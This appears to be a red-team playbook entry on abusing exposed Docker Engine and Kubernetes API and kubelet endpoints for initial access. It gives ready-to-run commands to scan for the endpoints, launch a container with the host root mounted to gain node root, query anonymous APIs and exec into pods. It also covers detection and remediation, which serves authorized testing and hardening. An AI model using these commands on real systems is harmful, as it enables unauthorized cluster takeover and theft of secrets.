---
id: IA-EXPOSED-CONTAINER-API
title: "Exposed Docker and Kubernetes API Abuse for Foothold"
category: initial-access
attack: ["T1190", "T1610", "T1613", "T1552.007"]
platforms: ["container", "cloud", "network", "linux"]
tags: ["docker", "kubernetes", "kubelet", "misconfiguration"]
tools: ["docker", "kubectl", "curl", "kubeletctl", "nmap"]
risk: high
---
# Exposed Docker and Kubernetes API Abuse for Foothold

> **ATT&CK:** T1190, T1610, T1613, T1552.007 · **Category:** Initial Access · **Platforms:** container, cloud, network, linux · **OPSEC risk:** high

## Overview

An unauthenticated Docker Engine API (tcp 2375) or a Kubernetes control plane that allows anonymous access (API server 6443/8443, or the kubelet read/exec API on 10250) lets an attacker enumerate and control containers remotely. With the Docker socket exposed, running a container that bind-mounts the host filesystem yields immediate root on the node; with an open kubelet or anonymous API server, an attacker lists workloads, reads mounted secrets, and may exec into pods. These misconfigurations are a direct path from the network to node/cluster compromise.

## Commands

```bash
# Discover exposed container management endpoints and whether TLS is in use.
nmap -sV -p2375,2376,6443,8443,10250 <TARGET>
# A response without TLS/auth confirms an open Docker Engine API; enumerate running containers.
docker -H tcp://<TARGET>:2375 version && docker -H tcp://<TARGET>:2375 ps
# Mount the host root into a container for node root access (document and minimise; this is high-impact).
docker -H tcp://<TARGET>:2375 run --rm -v /:/host -it alpine chroot /host sh
# Test anonymous Kubernetes API access; data returned means system:anonymous is over-privileged.
curl -sk "https://<TARGET>:6443/api/v1/namespaces/default/pods"
# Enumerate what the current (possibly anonymous) identity is allowed to do before acting.
kubectl --server=https://<TARGET>:6443 --insecure-skip-tls-verify auth can-i --list
# Read the kubelet pod list directly; an open kubelet often also permits exec/run.
curl -sk "https://<TARGET>:10250/pods"
# Execute a benign command inside a pod via an authentication-disabled kubelet to prove access.
kubeletctl -s <TARGET> exec "id" -p <POD> -n <NAMESPACE> -c <CONTAINER>
```

## Detection & OPSEC

The Kubernetes API server audit log records every request with the username (system:anonymous is a glaring indicator), verb, resource and source IP; kubelet and dockerd logs record container create/exec operations. Creating a privileged host-mounting container generates clear container-runtime events and is detected by runtime sensors such as Falco (sensitive mount, host namespace, shell in container). Scanners (kube-hunter, Shodan) and the control plane's own metrics flag internet-exposed 2375/6443/10250. This activity is loud: node-level EDR sees the new container process tree and any reverse connection.

## Remediation

Never expose the Docker API over plain TCP — use the local socket, or 2376 with mutual TLS client-cert auth. For Kubernetes, enable RBAC with least privilege, remove bindings that grant rights to system:anonymous/unauthenticated, and set the API server --anonymous-auth=false. Harden kubelets with --anonymous-auth=false and --authorization-mode=Webhook, keep the control plane off the public internet (private endpoint/bastion), apply NetworkPolicies and Pod Security Standards to block privileged/hostPath pods, mount secrets read-only with least scope, and alert on anonymous API calls and privileged container creation.

## References

- https://attack.mitre.org/techniques/T1610/
- https://attack.mitre.org/techniques/T1552/007/
- https://book.hacktricks.xyz/network-services-pentesting/2375-pentesting-docker

